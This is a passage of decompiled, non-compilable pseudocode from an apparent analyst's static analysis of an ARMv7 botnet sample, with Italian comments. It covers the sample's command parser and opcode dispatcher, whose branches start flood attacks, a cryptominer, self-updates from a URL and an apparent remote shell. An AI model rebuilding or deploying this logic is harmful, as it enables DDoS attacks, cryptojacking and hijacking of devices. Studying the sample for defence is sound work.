/* pkgd (STD000 v5) ARMv7l - Parser e dispatcher degli opcode.
 * Pseudocodice da analisi statica, non compilabile. Solo funzioni del malware.
 * I nomi sono assegnati in analisi; quelli con suffisso numerico hanno funzione non confermata. */

/* ==== parse_command  @0x0002b914 ==== */
undefined4 parse_command(undefined1 *param_1,undefined1 *param_2,undefined1 *param_3)

{
  uint uVar1;
  byte *pbVar2;
  ushort uVar3;
  undefined1 *puVar4;
  undefined1 *puVar5;
  ushort *puVar6;
  
  if (param_2 < (undefined1 *)0xf) {
    return 0;
  }
  *param_3 = *param_1;
  *(ushort *)(param_3 + 2) = *(ushort *)(param_1 + 1) >> 8 | *(ushort *)(param_1 + 1) << 8;
  uVar1 = *(uint *)(param_1 + 3);
  *(uint *)(param_3 + 4) =
       (uVar1 ^ (uVar1 >> 0x10 | uVar1 << 0x10)) >> 8 & 0xffff00ff ^ (uVar1 >> 8 | uVar1 << 0x18);
  *(ushort *)(param_3 + 8) = *(ushort *)(param_1 + 7) >> 8 | *(ushort *)(param_1 + 7) << 8;
  *(ushort *)(param_3 + 10) = *(ushort *)(param_1 + 9) >> 8 | *(ushort *)(param_1 + 9) << 8;
  *(ushort *)(param_3 + 0xc) = *(ushort *)(param_1 + 0xb) >> 8 | *(ushort *)(param_1 + 0xb) << 8;
  uVar1 = (uint)(*(ushort *)(param_1 + 0xd) >> 8) | (*(ushort *)(param_1 + 0xd) & 0xff) << 8;
  memset(param_3 + 0x10,0,0x4c);
  if ((uVar1 < 0x14) && ((undefined1 *)(uVar1 * 3 + 0xf) <= param_2)) {
    if (uVar1 == 0) {
      puVar5 = (undefined1 *)0x11;
      puVar4 = (undefined1 *)0xf;
    }
    else {
      puVar6 = (ushort *)(param_1 + 0x10);
      do {
        uVar3 = *puVar6;
        pbVar2 = (byte *)((int)puVar6 + -1);
        puVar4 = (undefined1 *)((2 - (int)param_1) + (int)puVar6);
        puVar6 = (ushort *)((int)puVar6 + 3);
        if (0x12 < *pbVar2) {
          return 0;
        }
        *(uint *)(param_3 + (*pbVar2 + 4) * 4) = (uint)(uVar3 >> 8) | (uVar3 & 0xff) << 8;
      } while (puVar6 != (ushort *)(param_1 + (uVar1 - 1 & 0xffff) * 3 + 0x13));
      puVar5 = puVar4 + 2;
    }
    if (puVar5 <= param_2) {
      uVar1 = (uint)(*(ushort *)(param_1 + (int)puVar4) >> 8) |
              (*(ushort *)(param_1 + (int)puVar4) & 0xff) << 8;
      *(uint *)(param_3 + 0x105c) = uVar1;
      if ((uVar1 < 0x1001) && (puVar4 = puVar5 + uVar1, puVar4 <= param_2)) {
        if (uVar1 != 0) {
          memcpy(param_3 + 0x5c,param_1 + (int)puVar5);
          puVar4 = puVar5 + *(int *)(param_3 + 0x105c);
        }
        puVar5 = puVar4 + 2;
        if (puVar5 <= param_2) {
          uVar1 = (uint)(*(ushort *)(param_1 + (int)puVar4) >> 8) |
                  (*(ushort *)(param_1 + (int)puVar4) & 0xff) << 8;
          *(uint *)(param_3 + 0x1160) = uVar1;
          if ((uVar1 < 0x101) && (puVar5 + uVar1 <= param_2)) {
            if (uVar1 != 0) {
              memcpy(param_3 + 0x1060,param_1 + (int)puVar5);
              return 1;
            }
            return 1;
          }
        }
      }
    }
  }
  return 0;
}

/* ==== dispatch_command  @0x0001e4dc ==== */
void dispatch_command(undefined4 param_1,undefined4 param_2,int param_3,int param_4)

{
  char cVar1;
  longlong lVar2;
  int iVar3;
  undefined2 uVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  int *piVar9;
  int iVar10;
  int extraout_r1;
  int extraout_r1_00;
  int *piVar11;
  uint uVar12;
  uint uVar13;
  char *pcVar14;
  uint uVar15;
  uint *puVar16;
  undefined4 *puVar17;
  char *pcVar18;
  byte *pbVar19;
  int iVar20;
  undefined1 uVar21;
  uint uVar22;
  bool bVar23;
  undefined8 uVar24;
  int local_3594;
  undefined4 local_3590;
  undefined4 local_358c;
  int local_3588;
  undefined4 uStack_3584;
  undefined4 uStack_3580;
  undefined4 local_357c;
  int local_3578;
  undefined4 local_3574;
  undefined4 local_3570;
  uint local_356c;
  int local_3568;
  undefined4 uStack_3564;
  undefined4 uStack_3560;
  byte local_346c [4];
  int local_3468;
  short local_3464;
  ushort local_3462;
  int local_3450;
  int local_3440;
  int local_343c;
  int local_3430;
  char acStack_3411 [1001];
  undefined4 auStack_3028 [774];
  uint local_2410;
  char local_240c [256];
  int local_230c;
  uint local_2308;
  undefined4 local_2304;
  undefined4 local_2300;
  undefined2 local_22fc;
  int local_22f8;
  undefined2 local_22f4;
  undefined2 local_22f0;
  undefined4 local_22e8;
  undefined1 auStack_22e4 [700];
  uint auStack_2028 [849];
  int local_12e4 [33];
  int local_1260;
  undefined4 local_125c;
  undefined4 local_1258;
  int local_1254;
  undefined4 local_1250;
  undefined1 auStack_1244 [128];
  undefined1 auStack_11c4 [32];
  int local_11a4;
  undefined4 local_11a0;
  undefined4 local_119c;
  char local_1198 [256];
  int local_1098;
  undefined4 local_1094;
  undefined4 local_1090;
  undefined4 local_108c [16];
  int local_104c;
  undefined2 local_1048;
  undefined4 local_1044;
  undefined4 local_1040;
  undefined4 local_103c;
  undefined4 local_1038;
  int local_1034;
  int local_1030;
  undefined1 local_102c [4096];
  int local_2c;
  
  uVar15 = DAT_0001f380;
  iVar8 = DAT_0001f37c;
  iVar7 = DAT_0001f378;
  iVar5 = DAT_0001f374;
  uVar22 = DAT_0001f370;
  iVar20 = DAT_0001f364 + 0x1e50c;
  if (*(int *)(DAT_0001f360 + 0x1e4fc) == 0) {
    pbVar19 = (byte *)(DAT_0001f368 + 0x1e623);
    pcVar18 = (char *)(DAT_0001f36c + 0x1e627);
    *(int *)(DAT_0001f360 + 0x1e4fc) = 1;
    do {
      uVar12 = iVar5 * (uVar22 + iVar7 + (uVar22 + iVar7 >> 0xd));
      pbVar19 = pbVar19 + 1;
      uVar12 = uVar12 + (uVar12 >> 0x11) & 7;
      uVar13 = iVar5 * (uVar22 + (uVar22 >> 0xd));
      uVar22 = uVar22 + iVar8;
      pcVar18 = pcVar18 + 1;
      *pcVar18 = (*pbVar19 << (8 - uVar12 & 0xff) | *pbVar19 >> uVar12) -
                 ((char)uVar13 + (char)(uVar13 >> 0x11));
      iVar3 = DAT_0001f38c;
      iVar10 = DAT_0001f384;
    } while (uVar22 != uVar15);
    pcVar18 = (char *)(DAT_0001f384 + 0x1e6a4);
    *(char **)(DAT_0001f388 + 0x1e6a8) = pcVar18;
    *(undefined1 *)(iVar10 + 0x1e710) = 0;
    iVar5 = 1;
    do {
      pcVar14 = pcVar18 + 1;
      bVar23 = iVar5 == 0xe;
      if (iVar5 < 0xf) {
        bVar23 = *pcVar18 == '\0';
      }
      if (bVar23) {
        *(char **)(iVar3 + 0x1e6bc + iVar5 * 4) = pcVar14;
        iVar5 = iVar5 + 1;
      }
      pcVar18 = pcVar14;
    } while ((char *)(iVar10 + 0x1e710) != pcVar14);
  }
  iVar5 = parse_command(param_1,param_2,local_346c);
  if (iVar5 == 0) {
    return;
  }
  puVar17 = auStack_3028;
  if (local_346c[0] < 0x19) {
    if (0xf < local_346c[0]) {
LAB_0001e5f0:
      iVar5 = FUN_00032d0c();
      if (iVar5 != 0) {
        return;
      }
    }
  }
  else if (local_346c[0] == 0x1d) goto LAB_0001e5f0;
  iVar5 = DAT_0001f3fc;
  switch(local_346c[0]) {
  case 1:
    local_2308 = CONCAT31(local_2308._1_3_,0x50);
    iVar5 = FUN_0004f294();
    local_2308 = local_2308 & 0xff;
    local_2304 = CONCAT31(local_2304._1_3_,iVar5 == 0);
    iVar5 = c2_send(param_3,&local_2308,5);
    if (iVar5 != 0) {
      shutdown(param_3,2);
    }
    break;
  case 2:
    break;
  case 3:
    iVar7 = 0;
    *(undefined1 *)(DAT_0001f3f8 + 0x1ee2c) = 0;
    iVar20 = DAT_0001f408;
    iVar8 = DAT_0001f400;
    iVar10 = *(int *)(iVar5 + 0x1ee30);
    *(undefined1 *)(DAT_0001f404 + 0x1ee4c) = 0;
    *(undefined1 *)(iVar8 + 0x1ee48) = 0;
    *(undefined1 *)(iVar20 + 0x1ee54) = 0;
    *(undefined1 *)(iVar8 + 0x23600) = 0;
    *(undefined1 *)(iVar8 + 0x21224) = 0;
    *(undefined1 *)(iVar8 + 0x259dc) = 0;
    *(undefined1 *)(iVar8 + 0x27db8) = 0;
    iVar8 = DAT_0001f40c;
    if (iVar10 != 0) {
      *(int *)(iVar5 + 0x1ee30) = 0;
      FUN_0004e184(iVar8 + 0x1ee80);
      piVar9 = (int *)(DAT_0001f410 + 0x1ee8c);
      puVar16 = (uint *)(DAT_0001f414 + 0x1ee9c);
      do {
        piVar9 = piVar9 + 1;
        if (*piVar9 != 0) {
          (&local_2308)[iVar7] = *puVar16;
          iVar7 = iVar7 + 1;
        }
        puVar16 = puVar16 + 1;
      } while ((int *)(DAT_0001f410 + 0x1ef0c) != piVar9);
      FUN_0004e7a4(DAT_0001f418 + 0x1eed0);
      if (0 < iVar7) {
        iVar5 = 0;
        puVar16 = &local_2308;
        do {
          iVar5 = iVar5 + 1;
          FUN_0004e17c(*puVar16,0);
          puVar16 = puVar16 + 1;
        } while (iVar5 != iVar7);
      }
    }
    break;
  case 4:
    restart_self();
    break;
  case 5:
    if ((int)local_2410 < 0x10) {
      uVar22 = local_2410;
      if ((int)local_2410 < 1) {
        return;
      }
    }
    else {
      uVar22 = 0xf;
    }
    uVar6 = memcpy(&local_2308,acStack_3411 + 1,uVar22);
    *(undefined1 *)((int)&local_2308 + uVar22) = 0;
    iVar5 = FUN_00048634(2,uVar6,&local_356c);
    if ((iVar5 == 1) && (local_356c != 0)) {
      set_attack_address();
    }
    break;
  case 6:
    break;
  case 7:
    break;
  case 8:
    break;
  case 9:
    break;
  case 10:
    break;
  case 0xb:
    break;
  case 0xc:
    break;
  case 0xd:
    break;
  case 0xe:
    break;
  case 0xf:
    break;
  case 0x10:
    start_flood(local_346c,*(undefined4 *)(iVar20 + DAT_0001f3f4));
    break;
  case 0x11:
    start_flood(local_346c,*(undefined4 *)(iVar20 + DAT_0001f3f0));
    break;
  case 0x12:
    start_flood(local_346c,*(undefined4 *)(iVar20 + DAT_0001f3ec));
    break;
  case 0x13:
    start_flood(local_346c,*(undefined4 *)(iVar20 + DAT_0001f3e8));
    break;
  case 0x14:
    start_flood(local_346c,*(undefined4 *)(iVar20 + DAT_0001f450));
    break;
  case 0x15:
    local_3594 = 0;
    local_3590 = 0;
    FUN_0001d09c(local_346c,&local_2308);
    FUN_0001dd20(local_346c,&local_358c,&local_3590,&local_356c,&local_3594);
    iVar7 = local_3594;
    memcpy(local_108c,&local_356c,local_3594 << 2);
    iVar5 = DAT_0001f43c;
    puVar17 = (undefined4 *)(DAT_0001f43c + 0x1f510);
    local_357c = local_358c;
    local_3578 = local_3588;
    local_3574 = uStack_3584;
    local_3570 = uStack_3580;
    local_104c = iVar7;
    uVar21 = (undefined1)local_3590;
    memset(puVar17,0,DAT_0001f440);
    *(int *)(iVar5 + 0x1f540) = local_3588;
    *(undefined4 *)(iVar5 + 0x1f52c) = local_2304;
    *(undefined4 *)(iVar5 + 0x1f530) = local_2300;
    *(uint *)(iVar5 + 0x1f528) = local_2308;
    *(undefined4 *)(iVar5 + 0x1f534) = local_1250;
    *(undefined2 *)(iVar5 + 0x1f538) = local_22fc;
    *(undefined2 *)(iVar5 + 0x1f53a) = local_22f0;
    *(uint *)(iVar5 + 0x1f520) = (uint)local_3462;
    *(undefined2 *)(iVar5 + 0x1f53c) = local_22f4;
    *(undefined4 *)(iVar5 + 0x205d8) = local_1258;
    *(undefined1 *)(iVar5 + 0x1f544) = uVar21;
    *(undefined4 *)(iVar5 + 0x205d4) = local_125c;
    *(int *)(iVar5 + 0x2067c) = local_11a4;
    *(undefined1 *)(iVar5 + 0x1f524) = 1;
    *puVar17 = local_357c;
    *(int *)(iVar5 + 0x1f514) = local_3578;
    *(undefined4 *)(iVar5 + 0x1f518) = local_3574;
    *(undefined4 *)(iVar5 + 0x1f51c) = local_3570;
    if (0 < local_11a4) {
      memcpy(iVar5 + 0x205dc,auStack_1244,local_11a4 << 2);
      memcpy((int)&DAT_0002065c + iVar5,auStack_11c4,local_11a4);
    }
    iVar5 = DAT_0001f454;
    if (local_1254 != 0) {
      memcpy(DAT_0001f454 + 0x1f6b1,auStack_22e4,local_12e4[0]);
      iVar8 = local_1260;
      *(int *)(&LAB_000206b4 + iVar5) = local_12e4[0];
      *(int *)(iVar5 + 0x20738) = local_1260;
      if ((0 < local_1260) &&
         (memcpy(&LAB_000206b8 + iVar5,local_12e4 + 1,local_1260 << 2), iVar8 != 1)) {
        uVar6 = FUN_0004a714();
        FUN_00043da0(uVar6,local_1260);
        iVar5 = DAT_0001f458;
        if (extraout_r1 < 1) {
          iVar7 = 0;
        }
        else {
          piVar11 = local_12e4;
          piVar9 = piVar11 + extraout_r1;
          iVar7 = 0;
          do {
            piVar11 = piVar11 + 1;
            iVar7 = iVar7 + *piVar11;
          } while (piVar11 != piVar9);
        }
        iVar8 = local_12e4[extraout_r1 + 1];
        memcpy(DAT_0001f458 + 0x1f739,auStack_22e4 + iVar7,iVar8);
        *(int *)(iVar5 + 0x2073c) = iVar8;
        *(int *)(iVar5 + 0x20740) = iVar8;
        *(undefined4 *)(iVar5 + 0x207c0) = 1;
        iVar7 = local_104c;
      }
    }
    iVar5 = DAT_0001f444;
    *(int *)(DAT_0001f444 + 0x207ac) = iVar7;
    *(undefined4 *)(iVar5 + 0x207b0) = local_22e8;
    if (0 < iVar7) {
      memcpy(iVar5 + 0x2076c,local_108c,iVar7 << 2);
    }
    iVar5 = DAT_0001f44c;
    iVar7 = DAT_0001f448 + 0x1f634;
    *(undefined4 *)(DAT_0001f448 + 0x206f4) = local_1090;
    spawn_flood_threads(iVar7,*(undefined4 *)(iVar20 + iVar5),1);
    break;
  case 0x16:
    FUN_0001d09c(local_346c,&local_2308);
    if (local_3450 == 0) {
      local_3450 = 1;
    }
    if (local_2410 - 1 < 0xff) {
      local_22f8 = local_3450;
      memcpy(&local_356c,acStack_3411 + 1);
      *(undefined1 *)((int)&local_356c + local_2410) = 0;
      if ((local_356c & 0xff) != 0) {
        local_3578 = 0;
        local_3574 = 0;
        local_3570 = 0;
        if (local_3464 == 0) {
          local_3464 = 0x50;
        }
        local_357c = 2;
        uVar4 = htons(local_3464);
        local_357c = CONCAT22(uVar4,(undefined2)local_357c);
        iVar5 = resolve_over_tls(&local_356c,&local_3578);
        if (iVar5 != 0) {
          local_3578 = FUN_00048330(local_3468);
        }
        iVar5 = DAT_0001f430;
        if (local_3578 != 0) {
          FUN_00031888(DAT_0001f430 + 0x20444,&local_356c,0x100);
          if (local_1198[0] == '\0') {
            *(undefined2 *)(iVar5 + 0x20544) = 0x2f;
          }
          else {
            FUN_00031888(iVar5 + 0x20544,local_1198,0x100);
          }
          iVar5 = DAT_0001f434;
          puVar17 = (undefined4 *)(DAT_0001f434 + 0x1f2cc);
          *(uint *)(DAT_0001f434 + 0x1f2dc) = (uint)local_3462;
          *(char *)(iVar5 + 0x1f2ee) = (char)local_22f8;
          *(undefined1 *)(iVar5 + 0x1f2e0) = 1;
          if (local_1098 < 1) {
            local_1098 = 0x100;
          }
          *(int *)(iVar5 + 0x20680) = local_1098;
          *(undefined4 *)(iVar5 + 0x20678) = local_11a0;
          *(undefined4 *)(iVar5 + 0x20688) = local_1094;
          *(undefined4 *)(iVar5 + 0x20380) = local_1090;
          *(undefined4 *)(iVar5 + 0x20694) = local_1040;
          *(undefined4 *)(iVar5 + 0x20698) = local_103c;
          *(undefined4 *)(iVar5 + 0x20690) = local_1044;
          *(undefined4 *)(iVar5 + 0x2067c) = local_119c;
          *(undefined4 *)(iVar5 + 0x203cc) = local_125c;
          iVar7 = DAT_0001f438;
          *puVar17 = local_357c;
          *(int *)(iVar5 + 0x1f2d0) = local_3578;
          *(undefined4 *)(iVar5 + 0x1f2d4) = local_3574;
          *(undefined4 *)(iVar5 + 0x1f2d8) = local_3570;
          *(undefined4 *)(iVar5 + 0x203d0) = local_1258;
          spawn_flood_threads(puVar17,*(undefined4 *)(iVar20 + iVar7),0);
        }
      }
    }
    break;
  case 0x17:
    FUN_0001d09c(local_346c,&local_2308);
    if (0 < local_343c) {
      local_1034 = local_343c;
    }
    if (0 < local_3440) {
      local_1030 = local_3440;
    }
    local_104c = local_2c;
    if (local_2c < 1) {
      local_2c = 0;
      local_102c[0] = 0;
      local_104c = 1;
    }
    local_108c[0] = FUN_00048330(local_3468);
    local_3574 = 0;
    local_3570 = 0;
    local_357c = CONCAT22(local_357c._2_2_,2);
    uVar4 = htons(local_3464);
    local_357c = CONCAT22(uVar4,(undefined2)local_357c);
    iVar7 = FUN_00048330(local_3468);
    iVar5 = DAT_0001f41c;
    puVar16 = (uint *)(DAT_0001f41c + 0x1f02c);
    local_356c = local_357c;
    uStack_3564 = local_3574;
    uStack_3560 = local_3570;
    local_3578 = iVar7;
    local_3568 = iVar7;
    memset(puVar16,0,DAT_0001f420);
    *(uint *)(iVar5 + 0x1f03c) = (uint)local_3462;
    *(undefined2 *)(iVar5 + 0x1f042) = (undefined2)local_2308;
    *(undefined2 *)(iVar5 + 0x1f044) = (undefined2)local_2304;
    *(undefined2 *)(iVar5 + 0x1f046) = (undefined2)local_2300;
    *(undefined4 *)(iVar5 + 0x1f048) = local_1250;
    *(undefined2 *)(iVar5 + 0x1f04c) = local_22fc;
    *(int *)(iVar5 + 0x1f050) = iVar7;
    *(undefined1 *)(iVar5 + 0x1f04e) = (undefined1)local_22f8;
    *(undefined4 *)(iVar5 + 0x20130) = local_1258;
    *(undefined4 *)(iVar5 + 0x2012c) = local_125c;
    *(int *)(iVar5 + 0x201d4) = local_11a4;
    *(undefined1 *)(iVar5 + 0x1f040) = 1;
    *puVar16 = local_356c;
    *(int *)(iVar5 + 0x1f030) = local_3568;
    *(undefined4 *)(iVar5 + 0x1f034) = uStack_3564;
    *(undefined4 *)(iVar5 + 0x1f038) = uStack_3560;
    if (0 < local_11a4) {
      memcpy(iVar5 + 0x20134,auStack_1244,local_11a4 << 2);
      memcpy(iVar5 + 0x201b4,auStack_11c4,local_11a4);
    }
    iVar5 = DAT_0001f45c;
    if (local_1254 != 0) {
      memcpy(DAT_0001f45c + 0x1f769,auStack_22e4,local_12e4[0]);
      iVar7 = local_1260;
      *(int *)(iVar5 + 0x2076c) = local_12e4[0];
      *(int *)(iVar5 + 0x207f0) = local_1260;
      if ((0 < local_1260) &&
         (memcpy(iVar5 + 0x20770,local_12e4 + 1,local_1260 << 2), iVar7 != 1)) {
        uVar6 = FUN_0004a714();
        FUN_00043da0(uVar6,local_1260);
        iVar5 = DAT_0001f460;
        if (extraout_r1_00 < 1) {
          iVar7 = 0;
        }
        else {
          piVar11 = local_12e4;
          piVar9 = piVar11 + extraout_r1_00;
          iVar7 = 0;
          do {
            piVar11 = piVar11 + 1;
            iVar7 = iVar7 + *piVar11;
          } while (piVar9 != piVar11);
        }
        iVar8 = local_12e4[extraout_r1_00 + 1];
        memcpy(DAT_0001f460 + 0x1f7f9,auStack_22e4 + iVar7,iVar8);
        *(int *)(iVar5 + 0x207fc) = iVar8;
        *(int *)(iVar5 + 0x20800) = iVar8;
        *(undefined4 *)(iVar5 + 0x20880) = 1;
      }
    }
    iVar5 = DAT_0001f424;
    *(undefined4 *)(DAT_0001f424 + 0x204c4) = local_1040;
    *(undefined4 *)(iVar5 + 0x204c8) = local_103c;
    *(undefined4 *)(iVar5 + 0x204cc) = local_1038;
    if (local_1098 < 1) {
      local_1098 = 0x100;
    }
    *(undefined4 *)(iVar5 + 0x204c0) = local_1044;
    *(int *)((int)&DAT_000204b0 + iVar5) = local_1098;
    *(undefined4 *)((int)&DAT_000204ac + iVar5) = local_119c;
    *(undefined4 *)(scanner_thread + iVar5 + 4) = local_1094;
    *(undefined4 *)((int)&DAT_000204a8 + iVar5) = local_11a0;
    *(undefined4 *)(iVar5 + 0x201b0) = local_1090;
    *(int *)(iVar5 + 0x201f4) = local_104c;
    *(undefined4 *)(iVar5 + 0x201f8) = local_22e8;
    *(undefined2 *)(iVar5 + 0x204bc) = local_1048;
    if (0 < local_104c) {
      memcpy(iVar5 + 0x201b4,local_108c,local_104c << 2);
    }
    iVar5 = DAT_0001f428;
    iVar7 = DAT_0001f428 + 0x1f194;
    *(int *)(DAT_0001f428 + 0x2056c) = local_1030;
    *(int *)(iVar5 + 0x20568) = local_1034;
    memcpy(iVar5 + 0x20570,local_102c,0x1000);
    spawn_flood_threads(iVar7,*(undefined4 *)(iVar20 + DAT_0001f42c),0);
    break;
  case 0x18:
    if (local_3468 != 0) {
      local_356c = FUN_00048330();
      iVar5 = FUN_000483c0(2,&local_356c,&local_2308,0x10);
      if (iVar5 != 0) {
        if (local_3430 == 0) {
          local_3430 = 0x1e;
        }
        engine_start_18(local_3464,&local_2308,local_3462,local_3430);
      }
    }
    break;
  case 0x19:
    if (0 < (int)local_2410) {
      uVar22 = local_2410;
      if ((int)DAT_0001f3e0 <= (int)local_2410) {
        uVar22 = DAT_0001f3e0;
      }
      piVar9 = (int *)thunk_FUN_000472c4(0xc);
      if (piVar9 != (int *)0x0) {
        iVar5 = thunk_FUN_000472c4(uVar22 + 1);
        piVar9[2] = iVar5;
        if (iVar5 == 0) {
          thunk_FUN_000463a8(piVar9);
          return;
        }
        memcpy(iVar5,acStack_3411 + 1,uVar22);
        piVar9[1] = param_4;
        *(undefined1 *)(iVar5 + uVar22) = 0;
        *piVar9 = param_3;
        FUN_0004d4ec(&local_2308);
        FUN_0004d538(&local_2308,0x20000);
        iVar5 = pthread_create(&local_356c,&local_2308,DAT_0001f3e4 + 0x1ecc0,piVar9);
        if (iVar5 == 0) {
          FUN_0004d4e4(&local_2308);
          FUN_0004e058(local_356c);
        }
        else {
          thunk_FUN_000463a8(piVar9[2]);
          thunk_FUN_000463a8(piVar9);
          FUN_0004d4e4(&local_2308);
        }
      }
    }
    break;
  case 0x1a:
    if (0 < (int)local_2410) {
      uVar22 = local_2410;
      if ((int)DAT_0001f3dc <= (int)local_2410) {
        uVar22 = DAT_0001f3dc;
      }
      memcpy(&local_2308,acStack_3411 + 1,uVar22);
      *(undefined1 *)((int)&local_2308 + uVar22) = 0;
      update_from_url();
    }
    break;
  case 0x1b:
    break;
  case 0x1c:
    break;
  case 0x1d:
    if (local_3468 != 0) {
      local_357c = FUN_00048330();
      iVar5 = FUN_000483c0(2,&local_357c,&local_356c,0x10);
      if (iVar5 != 0) {
        if ((int)local_2410 < 0) {
          uVar22 = 0;
        }
        else {
          uVar22 = local_2410;
          if ((int)DAT_0001f3d8 <= (int)local_2410) {
            uVar22 = DAT_0001f3d8;
          }
        }
        memcpy(&local_2308,acStack_3411 + 1,uVar22);
        *(undefined1 *)((int)&local_2308 + uVar22) = 0;
        engine_start_1d(local_3464,&local_356c,local_3462);
      }
    }
    break;
  case 0x1e:
    engine_stop();
    break;
  case 0x1f:
    iVar5 = sysconf(0x54);
    if (0 < iVar5) {
      uVar24 = FUN_00037c64();
      uVar22 = (int)((ulonglong)uVar24 >> 0x20) - (uint)((int)uVar24 == 0);
      bVar23 = 0x18fffffe < (int)uVar24 - 1U;
      if (uVar22 != 0 || uVar22 < bVar23) {
        uVar15 = (uint)local_3462;
        lVar2 = CONCAT44(uVar15 - 1,uVar22 - !bVar23);
        if (99 < uVar15 - 1) {
          uVar15 = 0x32;
        }
        iVar5 = iVar5 * uVar15;
        if (iVar5 < 100) {
          iVar5 = 1;
        }
        else {
          lVar2 = (longlong)iVar5 * (longlong)DAT_0001f3c8;
          iVar5 = (int)(lVar2 >> 0x25) - (iVar5 >> 0x1f);
          if (0x3f < iVar5) {
            iVar5 = 0x40;
          }
        }
        if (((0 < local_3430) && (local_3468 != 0)) && (local_3464 != 0)) {
          local_358c = FUN_00048330(local_3468,(int)lVar2);
          iVar7 = FUN_000483c0(2,&local_358c,&local_357c,0x10);
          if (iVar7 != 0) {
            uVar22 = local_2410 & ~((int)local_2410 >> 0x1f);
            if (0x7e < (int)uVar22) {
              uVar22 = 0x7f;
            }
            memcpy(&local_2308,acStack_3411 + 1,uVar22);
            puVar16 = (uint *)((int)auStack_2028 + uVar22);
            *(undefined1 *)((int)&local_2308 + uVar22) = 0;
            if ((char)local_2308 != '\0') {
              if (local_230c < 2) {
                puVar16 = &local_356c;
              }
              local_356c = CONCAT22(local_356c._2_2_,0x78);
              if (1 < local_230c) {
                puVar16 = &local_356c;
                iVar7 = 0;
                do {
                  uVar22 = (uint)(byte)local_240c[iVar7 + 1];
                  iVar8 = iVar7 + uVar22 + 2;
                  if (local_230c < iVar8) break;
                  if (uVar22 != 0 && local_240c[iVar7] == '\x05') {
                    if (0x3e < uVar22) {
                      uVar22 = 0x3f;
                    }
                    memcpy(puVar16,local_346c + iVar7 + 0x1062);
                    *(undefined1 *)((int)&local_356c + uVar22) = 0;
                  }
                  iVar7 = iVar8;
                } while (iVar8 + 2 <= local_230c);
              }
              miner_start(&local_357c,local_3464,&local_2308,puVar16,iVar5,local_3430);
            }
          }
        }
      }
    }
    break;
  case 0x20:
    break;
  case 0x21:
    miner_stop();
    break;
  case 0x22:
    if (*(int *)(DAT_0001f398 + 0x1e73c) != 0) goto LAB_0001f8cc;
LAB_0001e744:
    iVar5 = DAT_0001f3a0;
    *(int *)(DAT_0001f39c + 0x1e754) = *(int *)(DAT_0001f39c + 0x1e754) + 1;
    puVar17[-0x159] = 0xffffffff;
    uVar6 = *(undefined4 *)(iVar5 + 0x1e768);
    puVar17[-0x155] = 0;
    iVar7 = open(uVar6,DAT_0001f3a4);
    if (iVar7 < 0) {
LAB_0001f7f8:
      iVar5 = FUN_0004f374(&local_357c);
      if (iVar5 != 0) {
        return;
      }
      iVar5 = FUN_0004f374(&local_356c);
      if (iVar5 != 0) {
        close(puVar17[-0x155]);
        close(puVar17[-0x154]);
        return;
      }
      iVar5 = FUN_0004a824();
      if (iVar5 == 0) goto code_r0x0001f824;
      uVar6 = puVar17[-0x155];
      if (iVar5 < 0) {
        close(uVar6);
        close(puVar17[-0x154]);
        close(puVar17[-0x151]);
        close(puVar17[-0x150]);
        return;
      }
      *(int *)(DAT_0001f474 + 0x1fa5c) = iVar5;
      *(undefined4 *)(DAT_0001f478 + 0x1fa68) = 1;
      close(uVar6);
      close(puVar17[-0x150]);
      *(undefined4 *)(DAT_0001f47c + 0x1fa84) = puVar17[-0x154];
      iVar7 = puVar17[-0x151];
      *(int *)(DAT_0001f480 + 0x1fa94) = iVar7;
    }
    else {
      iVar8 = FUN_000479a4(iVar7,DAT_0001f3a8,&local_357c);
      if (((iVar8 != 0) || (iVar8 = FUN_000479a4(iVar7,DAT_0001f3ac,&local_358c), iVar8 != 0)) ||
         ((int)puVar17[-0x159] < 0)) {
LAB_0001f7f0:
        close(iVar7);
        goto LAB_0001f7f8;
      }
      snprintf(&local_2308,0x40,*(undefined4 *)(iVar5 + 0x1e76c));
      iVar5 = open(&local_2308,DAT_0001f3a4);
      if (iVar5 < 0) goto LAB_0001f7f0;
      iVar8 = FUN_0004d1f8(iVar5,&local_356c);
      if (iVar8 == 0) goto LAB_0001f964;
      while( true ) {
        iVar8 = FUN_0004a824();
        if (iVar8 != 0) break;
        FUN_0004f414();
        FUN_000479a4(iVar5,DAT_0001f468,0);
        FUN_0004f240(iVar5,0);
        FUN_0004f240(iVar5,1);
        FUN_0004f240(iVar5,2);
        if (2 < iVar5) {
          close(iVar5);
        }
        close(iVar7);
        if (2 < param_3) {
          close(param_3);
        }
        iVar8 = DAT_0001f46c;
        puVar17 = (undefined4 *)(DAT_0001f46c + 0x1f940);
        FUN_0004a760(*(undefined4 *)(DAT_0001f46c + 0x1f954),*(undefined4 *)(DAT_0001f46c + 0x1f958)
                     ,*(undefined4 *)(DAT_0001f46c + 0x1f95c),
                     *(undefined4 *)(DAT_0001f46c + 0x1f960),0);
        FUN_0004a760(*puVar17,*(undefined4 *)(iVar8 + 0x1f944),*(undefined4 *)(iVar8 + 0x1f960),0);
        FUN_0004f1fc(0x7f);
LAB_0001f964:
        puVar17[-0x14e] = puVar17[-0x14e] | 0x823b;
        puVar17[-0x151] = puVar17[-0x151] | 0x100;
        puVar17[-0x150] = puVar17[-0x150] | 5;
        FUN_0004d21c(iVar5);
      }
      if (iVar8 < 0) {
        close(iVar5);
        close(iVar7);
        return;
      }
      *(int *)(DAT_0001f3b0 + 0x1e834) = iVar8;
      *(undefined4 *)(DAT_0001f3b4 + 0x1e840) = 1;
      close(iVar5);
      *(int *)(DAT_0001f3b8 + 0x1e854) = iVar7;
      *(undefined4 *)(DAT_0001f3bc + 0x1e860) = 0xffffffff;
    }
    piVar9 = (int *)thunk_FUN_000472c4(0xc);
    if (piVar9 != (int *)0x0) {
      piVar9[2] = *(int *)(DAT_0001f3c0 + 0x1e880);
      *piVar9 = param_3;
      piVar9[1] = iVar7;
      FUN_0004d4ec(&local_2308);
      FUN_0004d538(&local_2308,0x20000);
      iVar5 = pthread_create(&local_358c,&local_2308,DAT_0001f3c4 + 0x1e8b8,piVar9);
      if (iVar5 == 0) {
        FUN_0004d4e4(&local_2308);
        FUN_0004e058(puVar17[-0x159]);
        return;
      }
      thunk_FUN_000463a8(piVar9);
      close_shell();
      FUN_0004d4e4(&local_2308);
      return;
    }
    goto LAB_0001e604;
  case 0x23:
    break;
  case 0x24:
    uVar15 = *(uint *)(DAT_0001f3cc + 0x1eaa8);
    uVar22 = uVar15;
    if (uVar15 != 0) {
      uVar22 = local_2410;
    }
    if ((uVar15 != 0 && local_2410 != 0) && -1 < (int)uVar22) {
      iVar5 = 0;
